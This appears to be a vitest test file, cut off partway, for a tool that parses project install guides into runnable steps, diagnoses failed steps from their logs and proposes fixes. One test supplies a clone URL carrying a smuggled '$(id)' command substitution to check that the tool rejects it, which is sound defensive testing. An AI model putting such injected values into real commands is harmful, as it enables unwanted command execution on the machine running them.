import { afterEach, describe, expect, it, vi } from "vitest";
import { emptyHanded, diagnose, diagnoseTimeout, failedDownload, hiddenError, isErrorLine, showsFailedTest } from "./diagnose";
import { diffLines } from "@/lib/diff";
import { asFile, bestAttempt, afterCut, fixRound, linkedGuides, startRun, testMachine } from "./engine";
import { Findings } from "./findings";
import { askNemotron } from "./nemotron";
import { installedVersions, isStale, newerThan, pinsOf, type Problem, type Project, proposeFix } from "./fix";
import { forMachine, guidePython, keepsRuns, packageName, readGuide, withFiles, withImport } from "./guide";
import { Container, Downloads, isDownloading, MACHINES } from "./machine";
import { networkRules } from "./network";
import { findPictures } from "./pictures";
import { choosePython, fits, namedPythons } from "./python";
import type { Run } from "./store";

const read = (markdown: string) => readGuide(markdown, "acme/Tiny-Model", "abc123")!;
const names = (markdown: string) => read(markdown).map((s) => s.name);
const block = (body: string, language = "") => `\`\`\`${language}\n${body}\n\`\`\``;

describe("reading a guide", () => {
  it("follows the first way to install when the guide offers several", () => {
    const own = "pip install git+https://github.com/acme/Tiny-Model.git";
    const setup = (markdown: string) => read(markdown).slice(2).flatMap((s) => s.commands);
    expect(setup(`${block("git clone https://github.com/acme/Tiny-Model\ncd Tiny-Model\npip install -e .")}\n**From GitHub**\n${block(own)}\n**From PyPI**\n${block("pip install tiny-model")}`)).toEqual(["pip install -e ."]);
    expect(setup(`${block("pip install tensorflow")}\nor\n${block("pip install tensorflow-gpu")}\nThen:\n${block("pip install tiny-model")}`)).toEqual(["pip install tensorflow", "pip install tiny-model"]);
    expect(setup(block("# With pip:\npip install tiny-model\n\n# or clone this repo:\ngit clone https://github.com/acme/Tiny-Model x\n\n# or use docker:\ndocker run -it tiny", "bash"))).toEqual(["pip install tiny-model"]);
    const source = "wget https://github.com/acme/Tiny-Model/archive/master.zip\nunzip master.zip\ncd Tiny-Model-master\npip install -r requirements.txt\npython setup.py install";
    expect(setup(`${block("import tiny\ntiny.go()", "python")}\n# Install\n${block("pip install tiny-model")}\nAlternatively download it:\n${block(source)}`).slice(0, -1)).toEqual(["pip install tiny-model"]);
  });

  it("follows the section that installs the project, and not a note about a driver before it", () => {
    const install = (markdown: string) => read(markdown).slice(2).flatMap((s) => s.commands);
    expect(install(`# Needs\n${block("pip install torch")}\n### GPU\nWith an old driver use \`pip install tool==1\`.\n${block("pip install nvidia-cublas-cu12")}\n# Install\n${block("pip install tiny-model")}`)).toEqual(["pip install torch", "pip install tiny-model"]);
    expect(install("# Setup\nRun:\n\n    pip install -U tiny-model\n\nTo update it, run:\n\n    pip install --upgrade --no-deps git+https://github.com/acme/Tiny-Model.git\n\n    - a list\n")).toEqual(["pip install -U tiny-model"]);
    expect(install(".. code:: bash\n\n    conda install tiny-model\n\nor via pip:\n\n.. code:: bash\n\n    pip install tiny-model\n")).toEqual(["pip install tiny-model"]);
    expect(install(`${block("# Ubuntu\nsudo apt install ffmpeg\n# Arch\nsudo pacman -S ffmpeg\n# Mac\nbrew install ffmpeg", "bash")}`)).toEqual(["sudo apt install ffmpeg"]);
    expect(install("<pre>pip install -r requirements.txt</pre>")).toEqual(["pip install -r requirements.txt"]);
  });

  it("keeps the environment that an earlier section makes", () => {
    const guide = `### Ubuntu\n${block("python3 -m venv .venv\nsource .venv/bin/activate\npip install uv\nuv venv --seed --python 3.7 .venv-py37\nsource .venv-py37/bin/activate\nsudo apt-get install cmake")}\n## Installation\n${block("git clone https://github.com/acme/Tiny-Model\ncd Tiny-Model\npip install -e .")}\n## Test\n${block("pytest")}`;
    expect(guidePython(read(guide))).toBe("3.7");
    expect(read(guide).flatMap((s) => s.commands)).toContain("sudo apt-get install cmake");
  });

  it("leaves out a block that the guide calls optional", () => {
    const guide = `## Installation\n${block("pip install tiny-model")}\nFor better graphs, you can optionally install plots.\n\nThis can cause problems.\n\n${block("sudo apt install graphviz\npip install plots")}\n## Usage\n${block("python -m tiny_model.demo")}`;
    expect(read(guide).flatMap((s) => s.commands)).not.toContain("pip install plots");
    expect(read(guide.replace("optionally ", "now ")).flatMap((s) => s.commands)).toContain("pip install plots");
  });

  it("limits a package in the guide when the source and its lists are not used", () => {
    const guide = `## Installation\n${block("pip install tiny-model")}`;
    const steps = read(guide);
    const step = steps.at(-1)!;
    const log = [{ level: "error" as const, text: "ModuleNotFoundError: No module named 'torchvision.transforms.functional_tensor'" }];
    const fixed = proposeFix({ guidePath: "README.md", files: { "README.md": guide, "requirements.txt": "torchvision\n" }, tree: [] }, { diagnosis: diagnose(log, "3.10"), step, command: step.commands.at(-1)!, log }, steps)!;
    expect(Object.keys(fixed.files)).toEqual(["README.md"]);
    expect(fixed.files["README.md"]).toContain("torchvision<0.17");
  });

  it("keeps NumPy before 2.4 for code that uses a small array as a number", () => {
    const guide = `## Installation\n${block("pip install tiny-model")}\n## Usage\n${block("python -m tiny_model.demo")}`;
    const steps = read(guide);
    const step = steps.at(-1)!;
    const log = ["TypeError: only 0-dimensional arrays can be converted to Python scalars", "ValueError: setting an array element with a sequence."].map((text) => ({ level: "error" as const, text }));
    const fixed = proposeFix({ guidePath: "README.md", files: { "README.md": guide }, tree: [] }, { diagnosis: diagnose(log, "3.12"), step, command: step.commands.at(-1)!, log }, steps)!;
    expect(fixed.files["README.md"]).toContain('pip install "numpy<2.4"');
  });

  it("does not take TensorFlow's look for a GPU as a need for one", () => {
    const line = "2026-12-26 15:42:00.750947: I tensorflow/stream_executor/platform/default/dso_loader.cc:53] Could not dlopen library 'libcuda.so.1'; dlerror: libcuda.so.1: cannot open shared object file";
    const texts = (list: string[]) => diagnose(list.map((text) => ({ level: "output" as const, text })), "3.7");
    expect(texts([line, "ModuleNotFoundError: No module named 'atari_py'"])).toMatchObject({ rule: "missing-module", subject: "atari_py" });
    expect(texts(["ImportError: libcuda.so.1: cannot open shared object file"]).title).toBe("This step needs a GPU");
    expect(texts(["main.py: error: the following arguments are required: --dataset, --dataroot"])).toMatchObject({ kind: "guide", cause: expect.stringContaining("--dataroot") });
  });

  it("never takes a command that only looks around as proof that the project works", () => {
    const steps = (body: string) => read(block(`pip install tiny-model\n${body}\npython b.py`)).slice(2).map((s) => s.name);
    const none = steps("");
    for (const look of ["echo $PATH", "git checkout main", 'python -c "import torch; print(torch.__version__)"', "nvidia-smi", "python --version", "pip install --no-index", "python a.py [your-folder]"])
      expect(steps(look), look).toEqual(none);
    expect(steps('python -c "import tiny_model; tiny_model.go()"')).not.toEqual(none);
    expect(steps("python a.py --size [1,2]")).toContain("Run a.py");
    expect(steps("poetry add tiny-model")).toEqual(none);
    expect(read(block("pip install tiny-model\necho hi > a.txt\npython b.py")).flatMap((s) => s.commands)).toContain("echo hi > a.txt");
  });

  it("keeps a variable with the command that uses it, and stops at a folder nobody can know", () => {
    expect(read(block('FLAGS="--size 64"\npython a.py $FLAGS')).at(-1)).toMatchObject({ name: "Run a.py", commands: ['FLAGS="--size 64"', "python a.py $FLAGS"] });
    expect(readGuide(block("$ git clone https://github.com/acme/Tiny-Model\n$ cd Tiny-Model/PATH_TO_PROJECT\n$ python main.py"), "acme/Tiny-Model", "c")).toBeNull();
  });

  it("finds the environment that the guide makes next to its first command", () => {
    const guide = `# Get it\n${block("git clone https://github.com/acme/Tiny-Model && cd Tiny-Model")}\n# Use it\n${block('python3 -m venv .venv\nsource .venv/bin/activate\npip install "uv<0.7"\npip3 install torch')}\n${block("python3 a.py")}`;
    expect(names(guide)).toEqual(["Clone the project", "Create environment", "Install torch", "Run a.py"]);
    expect(read(guide)[1].commands).toEqual(["python3 -m venv .venv", "source .venv/bin/activate", 'pip install "uv<0.7"']);
  });

  it("reads commands and package lists that are marked as Python", () => {
    expect(read(`${block("# python==3.9\ntorch==2.2.2\nseaborn", "python")}\n${block("pip install -r requirements.txt", "python")}`).at(-1)!.commands).toEqual(["pip install -r requirements.txt"]);
  });

  it("goes on to the next sections until something more than a download runs", () => {
    const guide = `# 0) Data\n${block("python -m spacy download en\npython download.py 124M\npython download.py 355M")}\n# 1) Prepare\n${block("python preprocess.py")}\n# 2) Train\n${block("python train.py")}\n# Extra\n${block("python other.py")}`;
    expect(read(guide).slice(2).flatMap((s) => s.commands)).toEqual(["python -m spacy download en", "python download.py 124M", "python preprocess.py", "python train.py"]);
    expect(names(`# 1. Clone\n${block("git clone https://github.com/acme/Tiny-Model\ncd Tiny-Model")}\n# 2. Install\n${block("pip install torch")}\n# 3. Run\n${block("python a.py")}`)).toEqual(["Clone the project", "Create environment", "Install torch", "Run a.py"]);
  });

  it("uses a command from a sentence only when no block runs something", () => {
    expect(names("## Examples\nExecute `python -m tiny.model` to run it.").at(-1)).toBe("Run python -m tiny.model");
    expect(names(`Use \`python old.py\` for more.\n${block("python new.py")}`).slice(2)).toEqual(["Run new.py"]);
  });

  it("does not blame a guide for an example that shows only a part", () => {
    expect(names(`${block("pip install tiny-model")}\n${block("from tiny import f\nf(images)", "python")}`)).toEqual(["Start in an empty folder", "Create environment", "Install tiny-model"]);
  });

  it("takes the picture that an example opens from the project, and skips the example when there is none", () => {
    const steps = read(`${block("pip install tiny-model")}\n${block("import tiny\ntiny.read('cat.jpg')", "python")}`);
    const got = withFiles(steps, "acme/Tiny-Model", "abc123", ["docs/old/cat.jpg", "examples/cat.jpg"])!.at(-1)!;
    expect(got.commands[0]).toBe("curl -sSfL -o cat.jpg https://raw.githubusercontent.com/acme/Tiny-Model/abc123/examples/cat.jpg");
    expect(got.note).toMatch(/does not say where to get cat\.jpg/);
    expect(withFiles(steps, "acme/Tiny-Model", "abc123", [])!.map((s) => s.kind)).not.toContain("run");
  });

  it("fetches a text file that an example reads only when the project has it", () => {
    const steps = read(`${block("pip install tiny-model")}\n${block("import tiny\ntiny.train_from_file('news.txt', epochs=1)\ntiny.save('out.txt')", "python")}`);
    const run = (tree: string[]) => withFiles(steps, "acme/Tiny-Model", "abc123", tree)!.at(-1)!.commands;
    expect(run(["data/news.txt", "docs/out.txt"])).toEqual(["curl -sSfL -o news.txt https://raw.githubusercontent.com/acme/Tiny-Model/abc123/data/news.txt", expect.stringContaining("train_from_file")]);
    expect(run([])).toEqual([expect.stringContaining("train_from_file")]);
  });

  it("finds the file with the instructions when the README only points to it", () => {
    expect(linkedGuides("See [here](./DEVELOPERS.md), [who](CONTRIBUTORS.md) and [b](docs/INSTALL.md#x).", ["DEVELOPERS.md", "CONTRIBUTORS.md"])).toEqual(["DEVELOPERS.md"]);
    const tree = ["manual/README.md", "python_bindings/README.md", "java/README.md", "manual/install.md"];
    expect(linkedGuides("All is [on this page](/manual/README.md).", tree)).toEqual(["manual/README.md"]);
    expect(linkedGuides("[Python](/python_bindings/README.md), [Java](/java/README.md), [install](install.md), [up](../../../etc/install.md)", tree, "manual/README.md")).toEqual(["python_bindings/README.md", "manual/install.md"]);
    expect(readGuide(block("mkdir data/DATASET_NAME\npython main.py --dataset DATASET_NAME"), "a/b", "c")).toBeNull();
  });

  it("follows indented commands and ignores a table of contents", () => {
    const guide = "# X\n    + [Install](#install)\n## Installation\n    $ git clone https://github.com/acme/Tiny-Model\n    $ cd Tiny-Model/\n    $ sudo pip3 install -r requirements.txt\n### Demo\n    $ python demo.py\n    Accuracy: 0.98";
    expect(names(guide)).toEqual(["Clone the project", "Install requirements", "Run demo.py"]);
    expect(read(guide)[1].commands).toEqual(["sudo pip3 install -r requirements.txt"]);
    expect(read(guide)[2].commands).toEqual(["python demo.py"]);
  });

  it("clones by itself when the guide does not say to, and tests the exact commit", () => {
    expect(read(block("pip install torch"))[0].commands).toEqual([
      "git clone https://github.com/acme/Tiny-Model Tiny-Model", "cd Tiny-Model", "git checkout -q abc123",
    ]);
  });

  it("uses the guide's own environment, or says that it added one", () => {
    const own = read(block("python -m venv .venv\nsource .venv/bin/activate\npip install torch", "bash"));
    expect(own[1]).toMatchObject({ commands: ["python -m venv .venv", "source .venv/bin/activate"] });
    expect(own[1].note).toBeUndefined();
    expect(read(block("pip install torch"))[1].note).toMatch(/does not mention/);
  });

  it("adds no environment when the guide installs for the whole system, because it would hide the packages", () => {
    expect(names(block("sudo pip3 install numpy\npython3 a.py"))).toEqual(["Clone the project", "Install numpy", "Run a.py"]);
  });

  it("does not mistake sample output for commands", () => {
    expect(names(`${block("pip install torch")}\n${block("ROMEO:\npython is a snake")}\n${block("python train.py")}`).slice(2)).toEqual(["Install torch", "Run train.py"]);
  });

  it("joins continued lines, keeps loops whole and drops comments", () => {
    const steps = read(block("# first\npip install \\\n  torch numpy  # both\nfor i in 1 2; do\n  python run.py $i\ndone", "sh").replace("numpy  # both\n", `numpy\n\`\`\`\n${"```"}sh\n`));
    expect(steps[2].commands).toEqual(["pip install torch numpy"]);
    expect(steps[3].commands).toEqual(["for i in 1 2; do\n  python run.py $i\ndone"]);
  });

  it("moves into a folder as part of the next step", () => {
    expect(read(`## Run\n${block("$ cd examples/a\n$ python3 a.py")}`).at(-1)).toMatchObject({ name: "Run a.py", commands: ["cd examples/a", "python3 a.py"] });
  });

  it("runs a Python example, but not one with blanks to fill in", () => {
    expect(names(block("from tiny import Model\nModel()", "python")).at(-1)).toBe("Run the example code");
    expect(readGuide(block("train(YourDataset())", "python"), "a/b", "c")).toBeNull();
  });

  it("does not use an install that is only mentioned after the first example", () => {
    const guide = `## Start\n${block("import tiny", "python")}\n## Compare\nYou have to \`pip install tiktoken\` to run this.`;
    expect(names(guide)).toEqual(["Clone the project", "Create environment", "Run the example code"]);
  });

  it("never clones a different address or accepts shell code as a folder", () => {
    const [clone] = read(block("git clone https://github.com/x/$(id).git\npip install torch"));
    expect(clone.commands[0]).toBe("git clone https://github.com/acme/Tiny-Model Tiny-Model");
  });

  it("tests a published package without its source", () => {
    const guide = `${block("pip install tiny_model")}\n${block("import tiny_model", "python")}`;
    expect(read(guide)[0].commands).toEqual(["mkdir ~/work", "cd ~/work"]);
    expect(read(`${guide}\n${block("python train.py")}`)[0].name).toBe("Clone the project");
  });

  it("splits chained commands and finds the environment among them", () => {
    const steps = read(block("$ git clone https://github.com/acme/Tiny-Model\n$ cd Tiny-Model && virtualenv env && source env/bin/activate\n$ pip3 install -r requirements.txt"));
    expect(steps.slice(1).map((s) => s.commands)).toEqual([["virtualenv env", "source env/bin/activate"], ["pip3 install -r requirements.txt"]]);
    expect(read(block('pip install torch\npython a.py "x && y"')).at(-1)!.commands).toEqual(['python a.py "x && y"']);
  });

  it("reads a command written as one line of code", () => {
    expect(names("## Installation\n\n```python setup.py install```\n\n## Usage\n\n```python train.py```\n\nText.").slice(2)).toEqual(["Install the project", "Run train.py"]);
  });

  it("reads reStructuredText, and adds no environment for a --user install", () => {
    const rst = "Tiny\n----\n\nInstall\n-------\n\nSimply do ``pip install --user tiny``.\n\nExample\n-------\n\n.. code-block:: python\n\n  import tiny\n  if tiny:\n    print(1)\n\nMore text.";
    expect(read(rst).slice(1).map((s) => s.commands[0])).toEqual(["pip install --user tiny", "python3 - <<'END_OF_EXAMPLE'\n\nimport tiny\nif tiny:\n  print(1)\n\nEND_OF_EXAMPLE"]);
  });

  it("builds before running, stays out of folders it did not make, and ignores the other way to install", () => {
    const guide = `${block("wget https://x.org/v1.zip\nunzip v1.zip\ncd tiny-1.0\nmake")}\nor \`pip install tiny\`\n${block("./tiny train")}`;
    expect(names(guide).slice(2)).toEqual(["Download files", "Unpack files", "Build the project", "Run ./tiny train"]);
    expect(read(guide)[0].commands[1]).toBe("cd Tiny-Model");
    expect(read(guide)[4].commands).toEqual(["cd tiny-1.0", "make"]);
  });

  it("uses the guide's own CPU commands on a machine without a GPU, and says so", () => {
    const guide = ["python data/prepare.py", "python train.py small.py", "python sample.py --out=x", "python train.py big.py --device=cpu", "python train.py small.py --device=cpu --steps=9", "python sample.py --out=x --device=cpu"].map((c) => block(c)).join("\nor:\n");
    const commands = (gpu: string | null) => forMachine(read(guide), { gpu }).slice(2).flatMap((s) => s.commands);
    expect(commands("L40S")).toEqual(["python data/prepare.py", "python train.py small.py", "python sample.py --out=x"]);
    expect(commands(null)).toEqual(["python data/prepare.py", "python train.py small.py --device=cpu --steps=9", "python sample.py --out=x --device=cpu"]);
    expect(forMachine(read(guide), { gpu: null })[3].note).toContain("With a GPU it is: python train.py small.py");
    expect(forMachine(read(guide), { gpu: "L40S" })[3].note).toBeUndefined();
  });

  it("changes no command that the guide does not also show for a CPU", () => {
    const guide = block("python train.py --lr=1\npython -m tiny.other --cpu\npython eval.py --device cpu");
    expect(forMachine(read(guide), { gpu: null }).slice(2).flatMap((s) => s.commands)).toEqual(["python train.py --lr=1", "python -m tiny.other --cpu"]);
  });

  it("does not enter the project twice when the guide clones it only after another install", () => {
    const guide = `# News\n${block("pip install other-tool")}\n# Docs\n${block("git clone https://github.com/acme/tiny-model\ncd tiny-model\npip install -r requirements.txt")}\n${block("python detect.py")}`;
    const steps = read(guide);
    expect(steps[0].commands.slice(0, 2)).toEqual([expect.stringMatching(/^git clone \S+tiny-model/i), "cd tiny-model"]);
    expect(steps.slice(2).flatMap((s) => s.commands)).toEqual(["pip install other-tool", "pip install -r requirements.txt", "python detect.py"]);
  });

  it("keeps the clone of another repository that the guide needs", () => {
    const steps = read(block("git clone https://github.com/acme/tiny-model\ncd tiny-model\ngit clone https://github.com/other/helper\npip install -e helper\npython run.py"));
    expect(steps.slice(2).map((s) => [s.name, ...s.commands])).toEqual([
      ["Clone helper", "git clone https://github.com/other/helper"],
      [expect.any(String), "pip install -e helper"],
      ["Run run.py", "python run.py"],
    ]);
  });

  it("runs a Python example together with the ones it continues", () => {
    const guide = `${block("pip install tiny-model")}\n${block("from tiny import Model\nm = Model()", "python")}\n${block("# m again\nm.train()", "python")}`;
    const [, second] = read(guide).slice(-2);
    expect(second.commands[0]).toContain("m = Model()\n# The guide's next example:\n# m again\nm.train()");
    expect(second.note).toMatch(/continues the one before/);
    const apart = `${block("import tiny\nm = 1", "python")}\n${block("import tiny\n# not m\nprint('m')", "python")}`;
    expect(read(apart).at(-1)!.commands[0]).toBe("python3 - <<'END_OF_EXAMPLE'\nimport tiny\n# not m\nprint('m')\nEND_OF_EXAMPLE");
  });

  it("skips a Windows program, because the machines run Ubuntu", () => {
    const guide = `${block("pip install torch")}\n## Windows\n${block("./tiny.exe -i a.jpg")}\n## Python\n${block("python a.py")}`;
    expect(names(guide).slice(2)).toEqual(["Install torch", "Run a.py"]);
  });

  it("installs the published package once, and says which extras it left out", () => {
    const guide = `${["pip install tiny-learn", "pip install tiny-learn[plot]", "pip install tiny-learn", "wget https://x.org/v1.zip\nunzip v1.zip\nrm v1.zip\ncd tiny-1", "python -m pip install -e ."].map((c) => block(c, "bash")).join("\n")}\n${block("import tiny", "python")}`;
    const steps = readGuide(guide, "acme/tiny", "abc", "tiny-learn")!;
    expect(steps.map((s) => s.name)).toEqual(["Start in an empty folder", "Create environment", "Install tiny-learn", "Run the example code"]);
    expect(steps[2].note).toContain("tiny-learn[plot]");
    // A script needs the source, so both installs stay.
    expect(readGuide(`${guide}\n${block("python train.py")}`, "acme/tiny", "abc", "tiny-learn")!.map((s) => s.name)).toContain("Install the project");
  });

  it("finds the name a project has on PyPI", () => {
    expect(packageName({ "pyproject.toml": '[project]\nname = "tiny-learn"\n[[project.maintainers]]\nname = "Someone"' })).toBe("tiny-learn");
    expect(packageName({ "setup.py": "setup(\n  name='tiny')" })).toBe("tiny");
    expect(packageName({ "pyproject.toml": '[tool.x]\nname = "other"' })).toBeUndefined();
  });

  it("imports the project when its guide only installs, and leaves other guides alone", () => {
    const install = read(block("pip install -r requirements.txt"));
    const tree = ["tiny_model/__init__.py", "tiny_model/nn/__init__.py", "extra/__init__.py", "tests/__init__.py"];
    const last = withImport(install, "acme/Tiny-Model", tree)!.at(-1)!;
    expect(last).toMatchObject({ id: "s4", kind: "run", commands: ['python3 -c "import tiny_model"'], note: expect.stringContaining("This step is ours") });
    expect(withImport(install, "acme/other", ["src/core/__init__.py", "docs/__init__.py"])!.at(-1)!.name).toBe("Import core");
    expect(withImport(install, "acme/other", tree)).toBe(install);
    const runs = read(block("pip install x\npython a.py"));
    expect(withImport(runs, "acme/Tiny-Model", tree)).toBe(runs);
  });

  it("returns null when there is nothing to run", () => {
    expect(readGuide("# Hello\nJust text.", "a/b", "c")).toBeNull();
  });
});

const why = (...lines: string[]) => diagnose(lines.map((text) => ({ level: "output", text })), "3.12");

describe("explaining a failure", () => {
  it.each([
    ["error: externally-managed-environment", "guide", "Ubuntu 24.04 blocks this install command"],
    ["ModuleNotFoundError: No module named 'distutils.core'", "guide", "Python 3.12 no longer includes distutils"],
    ["ModuleNotFoundError: No module named 'setuptools'", "guide", "The guide needs setuptools but never installs it"],
    ["ModuleNotFoundError: No module named 'cv2'", "guide", "The guide never installs opencv-python"],
    ["ERROR: No matching distribution found for torch==1.13.1", "guide", "torch==1.13.1 is not available for Python 3.12"],
    ["AttributeError: module 'numpy' has no attribute 'float'", "guide", "The code does not work with the current NumPy"],
    ["ValueError: setting an array element with a sequence. The requested array has an inhomogeneous shape after 2 dimensions.", "guide", "The code does not work with the current NumPy"],
    ["SyntaxError: Missing parentheses in call to 'print'. Did you mean print(...)?", "guide", "The code is written for Python 2"],
    ["TypeError: Descriptors cannot be created directly.", "guide", "An installed package does not work with the current protobuf"],
    ["AssertionError: Torch not compiled with CUDA enabled", "untested", "This step needs a GPU"],
    ["curl: (6) Could not resolve host: huggingface.co", "untested", "Could not reach huggingface.co"],
    ["bash: line 3: conda: command not found", "untested", "This machine does not have conda"],
    ["bash: line 3: ffmpeg: command not found", "guide", "The guide never installs ffmpeg"],
    ["ModuleNotFoundError: No module named 'annoy.annoylib'", "unknown", "annoy has no part called annoylib"],
    ["src/args.cc:474:3: error: 'uint64_t' was not declared in this scope", "unknown", "The C++ code does not build with this compiler"],
    ["ModuleNotFoundError: No module named 'torchvision.transforms.functional_tensor'", "guide", "The code does not match the installed torchvision"],
    ["RuntimeError: Numpy is not available", "guide", "An installed package does not work with NumPy 2"],
    ["cause: error sending request for url (https://github.com/x/cpython-3.8.tar.gz)", "untested", "Could not reach github.com"],
    ["RuntimeError: Cannot install on Python version 3.12.3; only versions >=3.8,<3.12 are supported.", "guide", "A package does not support Python 3.12"],
    ["ERROR: Package 'tiny' requires a different Python: 3.12.3 not in '<3.11,>=3.7'", "guide", "A package does not support Python 3.12"],
    ["RuntimeError: shapes do not match", "unknown", "This step stopped with an error"],
  ])("%s", (line, kind, title) => {
    expect(why("Some output", line)).toMatchObject({ kind, title, text: line });
  });

  it("blames the network when pip fails only because it had no connection", () => {
    expect(why(
      "HTTPSConnectionPool(host='download.pytorch.org', port=443): Max retries exceeded",
      "ERROR: No matching distribution found for torch",
    ).title).toBe("Could not reach download.pytorch.org");
  });

  it("notices a download that a script went on without", () => {
    const log = (...lines: string[]) => lines.map((text) => ({ level: "output" as const, text }));
    const refused = log("Connecting to data.example.org (data.example.org)|1.2.3.4|:443... connected.", "Unable to establish SSL connection.", "Epoch 1");
    expect(failedDownload(refused)).toMatchObject({ kind: "untested", title: "Could not reach data.example.org", text: "Unable to establish SSL connection." });
    expect(failedDownload(log("2026-12-22 18:06:09 ERROR 404: Not Found."))).toMatchObject({ kind: "guide", title: "A download no longer exists" });
    expect(failedDownload(log("Saving to: 'data.zip'", "Epoch 1, error 0.4"))).toBeNull();
  });

  it("tells a download in progress from training and from a complete download", () => {
    const lines = ["Fetching model:  45%|####5     | 224M/498M [00:50<01:00, 4.51Mb/s]", " 315000K .......... .......... .......... 98% 5.10M 1s", "Fetching model: 100%|##########| 498M/498M [01:50<00:00, 4.51Mb/s]", "vocab.bpe: 457kb [00:00, 3.86Mb/s]", " 45%|####5     | 45/100 [00:50<01:00, 1.1it/s]", "Epoch 1: 45% done"];
    expect(lines.map(isDownloading)).toEqual([true, true, false, false, false, false]);
  });

  it("quotes the real error of a failed build, not pip's summary", () => {
    expect(why("ValueError: no compiler", "error: metadata-generation-failed").text).toBe("ValueError: no compiler");
    expect(why("error: metadata-generation-failed").text).toBe("error: metadata-generation-failed");
  });

  it("tells a search without an end from an install that is only slow", () => {
    const slow = [{ level: "output" as const, text: "Downloading torch (800 MB)" }];
    expect(diagnoseTimeout(slow, "pip install torch", 30, "3.10")).toMatchObject({ kind: "untested", title: "This step took too long" });
    const text = "INFO: pip is still looking at multiple versions of numba to determine which version is compatible with other requirements. This could take a while.";
    const trying = { level: "output" as const, text: "  Downloading numba-0.49.0.tar.gz (2 MB)" };
    expect(diagnoseTimeout([{ level: "output", text }, trying], "pip install -r requirements.txt", 30, "3.10")).toMatchObject({ kind: "guide", rule: "no-set", text });
    // pip had made its choice, so only the download was slow.
    expect(diagnoseTimeout([{ level: "output", text }, trying, ...slow], "pip install -r requirements.txt", 30, "3.10").kind).toBe("untested");
  });

  describe("an error that a program hides", () => {
    const hidden = (...lines: string[]) => hiddenError(lines.map((text) => ({ level: "output" as const, text })), "3.10");
    const half = "Error \"slow_conv2d_cpu\" not implemented for 'Half'";

    it("is found when it is the last thing the program says", () => {
      expect(hidden("Loading", "Error: could not read a.png", "Try another folder.")).toMatchObject({ kind: "unknown", title: "The program hides an error", text: "Error: could not read a.png" });
      expect(hidden("Testing 0", "ModuleNotFoundError: No module named 'numpy'")).toMatchObject({ rule: "missing-module", kind: "guide" });
    });

    it("is found when it came again and again, even if the program then says it is done", () => {
      expect(hidden("Testing 0", half, "Testing 1", half, "Testing 2", half, "a", "b", "Done.")).toMatchObject({ kind: "untested", title: "This step needs a GPU", cause: expect.stringContaining("3 times"), text: half });
    });

    it("is not made out of measured values, one error on the way, or messages that mean nothing", () => {
      expect(hidden("Mean Squared Error: 13.2", "Error: 0.31", "MeanAbsoluteError: 0.2", "ERROR rate: 5%")).toBeNull();
      expect(hidden("Error: no cache found", "Epoch 1", "Epoch 2", "Epoch 3")).toBeNull();
      expect(hidden(...Array(4).fill("Failed to download (trying next):"), "Done")).toBeNull();
      expect(hidden(...Array(5).fill("AttributeError: 'MessageFactory' object has no attribute 'GetPrototype'"))).toBeNull();
      expect(hidden("Saved.", "Exception ignored in: <function Pool.__del__ at 0x7f>", "Traceback (most recent call last):", "TypeError: 'NoneType' object is not callable")).toBeNull();
    });
  });

  it("marks only real error lines", () => {
    expect(["ERROR: x", "ValueError: x", "fatal: x", "Traceback (most recent call last):"].every(isErrorLine)).toBe(true);
    expect(["Installing error-prone", "0 errors", "Downloading exceptiongroup"].some(isErrorLine)).toBe(false);
  });
});

/** Fails at the command that contains `failing`, applies the fix, and reads the changed guide again. */
function fix(guide: string, failing: string, error: string, files: Record<string, string> = {}, tree: string[] = [], more: Partial<Problem> = {}) {
  const project: Project = { guidePath: "README.md", files: { "README.md": guide, ...files }, tree };
  const steps = read(guide);
  const step = steps.find((s) => s.commands.some((c) => c.includes(failing)))!;
  const log = error.split("\n").map((text) => ({ level: "output" as const, text }));
  const problem = { diagnosis: diagnose(log, "3.12"), step, command: step.commands.find((c) => c.includes(failing))!, log, ...more };
  const result = proposeFix(project, problem, steps);
  if (!result) return null;
  const after = { ...project.files, ...result.files };
  return { ...result, after, commands: read(after["README.md"]).slice(1).flatMap((s) => s.commands) };
}

describe("fixing a guide", () => {
  it("replaces sudo pip with an environment, in the guide's own style", () => {
    const guide = "## Install\n    $ cd Tiny-Model\n    $ sudo pip3 install -r requirements.txt\n    $ python3 a.py";
    const fixed = fix(guide, "sudo", "error: externally-managed-environment")!;
    expect(fixed.commands).toEqual(["python3 -m venv .venv", "source .venv/bin/activate", "pip3 install -r requirements.txt", "python3 a.py"]);
    expect(fixed.after["README.md"]).toContain("    $ source .venv/bin/activate\n    $ pip3 install");
  });

  it("renames sklearn only where it is a dependency", () => {
    const fixed = fix(block("pip install -r requirements.txt"), "pip", "The 'sklearn' PyPI package is deprecated", {
      "requirements.txt": "numpy\nsklearn\nsklearn-extra\n",
      "setup.py": "import sklearn\nsetup(install_requires=['sklearn>=0.2'])",
    })!;
    expect(fixed.after["requirements.txt"]).toBe("numpy\nscikit-learn\nsklearn-extra\n");
    expect(fixed.after["setup.py"]).toBe("import sklearn\nsetup(install_requires=['scikit-learn>=0.2'])");
  });

  it("modernises setup.py install", () => {
    expect(fix("    $ python setup.py install", "setup.py", "ModuleNotFoundError: No module named 'setuptools'")!.commands).toContain("pip install .");
  });

  it("changes a command that is a whole block on one line", () => {
    const guide = "## Installation\n\n```python setup.py install```\n\n## Usage\n\n```python train.py```\n";
    const fixed = fix(guide, "setup.py", "error: Couldn't find a setup script in /tmp/easy_install-56x3/scipy-2.0.0rc1.tar.gz")!;
    expect(fixed.after["README.md"]).toBe(guide.replace("python setup.py install", "pip install ."));
    expect(fix(guide, "setup.py", "error: externally-managed-environment")!.after["README.md"]).toContain("```bash\npython3 -m venv .venv\n");
  });

  it("adds a missing package after the other installs", () => {
    const guide = `${block("git clone https://github.com/acme/Tiny-Model\ncd Tiny-Model\npip install -e .")}\n${block("import tiny", "python")}`;
    expect(fix(guide, "import tiny", "ModuleNotFoundError: No module named 'numpy'")!.after["README.md"]).toContain("pip install -e .\npip install numpy\n```");
  });

  it("uses the project's own list when the guide forgot it, and adds a block before the example", () => {
    const fixed = fix(`## Start\nTry it:\n\n${block("import tiny", "python")}`, "import tiny", "ModuleNotFoundError: No module named 'regex'", { "requirements.txt": "regex\ntiktoken" })!;
    expect(fixed.commands.slice(2)).toEqual(["pip install -r requirements.txt", "python3 - <<'END_OF_EXAMPLE'\nimport tiny\nEND_OF_EXAMPLE"]);
  });

  it("corrects the path of a folder, also from inside another one", () => {
    const tree = ["tasks/adding/main.py", "tasks/copy/main.py", "docs/copy.md"];
    const guide = (first: string) => block(`${first}\npython a.py\n\ncd copy/\npython main.py`);
    const error = (folder: string) => `bash: line 6: cd: ${folder}: No such file or directory`;
